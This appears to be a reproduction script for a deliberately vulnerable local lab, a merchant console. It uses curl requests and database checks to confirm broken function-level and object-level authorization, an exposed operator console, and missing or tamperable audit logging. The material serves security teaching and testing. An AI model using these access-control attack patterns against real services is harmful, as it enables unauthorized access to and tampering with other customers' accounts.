#!/usr/bin/env bash
# main（脆弱構成）で4つの層の不備が再現することを確かめる。1件でも期待と違えば終了コード 1。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-18780}"
BASE_URL="http://127.0.0.1:${PORT}"
SERVICE_ID="jusnity-merchant-console-lab"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

# req <METHOD> <URL> <TOKEN or -> <OUTFILE> : HTTP ステータスを標準出力に出す（接続できなければ 000）
req() {
  local method="$1" url="$2" token="$3" out="$4"
  if [[ "$token" == "-" ]]; then
    curl -s -o "$out" -w '%{http_code}' -m 5 -X "$method" "$url" || true
  else
    curl -s -o "$out" -w '%{http_code}' -m 5 -X "$method" -H "Authorization: Bearer ${token}" "$url" || true
  fi
}

expect_code() {
  local label="$1" want="$2" got="$3"
  if [[ "$got" != "$want" ]]; then
    echo "FAIL: ${label}: expected HTTP ${want}, got ${got}" >&2
    exit 1
  fi
}

psql_db() {
  docker compose exec -T db psql -U postgres -d lab_merchant_console -v ON_ERROR_STOP=1 -t -A -c "$1"
}

echo "=== [0] Waiting for ${SERVICE_ID} on ${BASE_URL}/ready ==="
ready_ok=0
for _ in $(seq 1 30); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-merchant-console-lab" and d.get("accounts_seeded")==5 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: ${SERVICE_ID} did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

echo "=== [1] Function-level authorization: a merchant account calls the operator export function ==="
# 攻撃を先に確かめる（solution に当てたとき、対照ではなく攻撃の行で落ちるように）
code="$(req GET "${BASE_URL}/ops/api/accounts/export" tok_merchant_b_owner "$TMP_DIR/export_b.json")"
expect_code "merchant B -> operator export" 200 "$code"
code="$(req GET "${BASE_URL}/ops/api/accounts" tok_merchant_b_owner "$TMP_DIR/search_b.json")"
expect_code "merchant B -> operator search (control: this function IS restricted)" 403 "$code"
code="$(req GET "${BASE_URL}/ops/api/accounts/export" - "$TMP_DIR/export_anon.json")"
expect_code "unauthenticated -> operator export (control: login is still required)" 401 "$code"
python3 - "$TMP_DIR/export_b.json" <<'PY'
import json, pathlib, sys
d = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
items = d.get("items") if isinstance(d, dict) else None
if not isinstance(items, list) or len(items) != 5:
    sys.exit(f"FAIL: expected 5 exported merchant accounts, got {d!r:.200}")
merchants = {x.get("merchant_id") for x in items}
emails = {x.get("email") for x in items}
if merchants != {1, 2, 3}:
    sys.exit(f"FAIL: expected accounts of merchants 1,2,3, got {merchants}")
for e in ("taro.yamada@example.invalid", "ichiro.suzuki@example.invalid", "shop-a-staff@example.invalid"):
    if e not in emails:
        sys.exit(f"FAIL: expected other merchants' email {e} in export")
if not all(isinstance(x.get("account_id"), int) and x.get("username") for x in items):
    sys.exit("FAIL: expected account_id (internal identifier) and username in every row")
print("REPRODUCED [1]: merchant B (role=merchant_owner) exported 5 accounts of 3 merchants "
      "(username, email, internal account_id) via /ops/api/accounts/export, while /ops/api/accounts returned 403.")
PY

echo "=== [2] Object-level authorization: merchant A reads / deactivates merchant B's account by id ==="
psql_db "UPDATE lab_accounts SET is_active = TRUE WHERE account_id = 1004;" > /dev/null
code="$(req GET "${BASE_URL}/portal/api/accounts" tok_merchant_a_owner "$TMP_DIR/list_a.json")"
expect_code "merchant A -> own account list (control)" 200 "$code"
code="$(req GET "${BASE_URL}/portal/api/accounts/1003" tok_merchant_a_owner "$TMP_DIR/detail_1003.json")"
expect_code "merchant A -> account 1003 (merchant B)" 200 "$code"
code="$(req POST "${BASE_URL}/portal/api/accounts/1004/deactivate" tok_merchant_a_owner "$TMP_DIR/deact_1004.json")"
expect_code "merchant A -> deactivate account 1004 (merchant B)" 200 "$code"
state_1004="$(psql_db "SELECT is_active FROM lab_accounts WHERE account_id = 1004;")"
python3 - "$TMP_DIR/list_a.json" "$TMP_DIR/detail_1003.json" "$state_1004" <<'PY'
import json, pathlib, sys
lst = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
det = json.loads(pathlib.Path(sys.argv[2]).read_text(encoding="utf-8"))
if sorted(x["account_id"] for x in lst.get("items", [])) != [1001, 1002]:
    sys.exit(f"FAIL: merchant A own list should be [1001, 1002], got {lst}")
if det.get("merchant_id") != 2 or det.get("email") != "hanako.sato@example.invalid":
    sys.exit(f"FAIL: expected merchant B's account 1003 to be readable on main, got {det}")
if sys.argv[3].strip() != "f":
    sys.exit(f"FAIL: expected account 1004 to be deactivated by merchant A, DB is_active={sys.argv[3]!r}")
print("REPRODUCED [2]: merchant A read account 1003 of merchant B (email=hanako.sato@example.invalid) "
      "and deactivated account 1004 of merchant B (DB is_active=f).")
PY
psql_db "UPDATE lab_accounts SET is_active = TRUE WHERE account_id = 1004;" > /dev/null

echo "=== [3] Configuration: the operator console (/ops/) is reachable on the public entry ${PORT} ==="
code="$(req GET "${BASE_URL}/ops/api/accounts" tok_ops_admin "$TMP_DIR/ops_public.json")"
expect_code "ops admin -> /ops/api/accounts through the public entry" 200 "$code"
python3 - "$TMP_DIR/ops_public.json" <<'PY'
import json, pathlib, sys
d = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
if d.get("count") != 5:
    sys.exit(f"FAIL: expected operator search result count=5 on public entry, got {d!r:.200}")
print("REPRODUCED [3]: the operator search function answered on the same public entry as the merchant portal.")
PY

echo "=== [4] Monitoring: repeated access-control failures are neither recorded, alerted nor blocked ==="
pre_audit="$(psql_db "SELECT count(*) FROM access_audit_logs;")"
pre_alert="$(psql_db "SELECT count(*) FROM security_alerts;")"
for i in $(seq 1 6); do
  code="$(req GET "${BASE_URL}/ops/api/accounts?q=probe${i}" tok_merchant_c_owner "$TMP_DIR/burst.json")"
  expect_code "merchant C -> operator search (attempt ${i})" 403 "$code"
done
code="$(req GET "${BASE_URL}/portal/api/me" tok_merchant_c_owner "$TMP_DIR/me_c.json")"
expect_code "merchant C -> /portal/api/me after 6 denied attempts (still not blocked)" 200 "$code"
post_audit="$(psql_db "SELECT count(*) FROM access_audit_logs;")"
post_alert="$(psql_db "SELECT count(*) FROM security_alerts;")"
if [[ "$post_audit" != "$pre_audit" || "$post_alert" != "$pre_alert" ]]; then
  echo "FAIL: expected no new audit rows / alerts on main (audit ${pre_audit}->${post_audit}, alerts ${pre_alert}->${post_alert})" >&2
  exit 1
fi
tamper="$(docker compose exec -T api python3 -c '
import os, psycopg
with psycopg.connect(os.environ["DATABASE_URL"]) as conn:
    try:
        conn.execute("DELETE FROM access_audit_logs")
        conn.execute("UPDATE security_alerts SET reason = reason")
        print("tamper_allowed")
    except psycopg.Error as e:
        print("tamper_denied:" + str(e.sqlstate))
    finally:
        conn.rollback()
')"
if [[ "$tamper" != "tamper_allowed" ]]; then
  echo "FAIL: expected the app DB role to be able to delete/update audit tables on main, got ${tamper}" >&2
  exit 1
fi
echo "REPRODUCED [4]: 6 denied attempts by merchant C -> new audit rows=0, alerts=0, account not blocked; app role can DELETE/UPDATE audit tables (rolled back)."

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
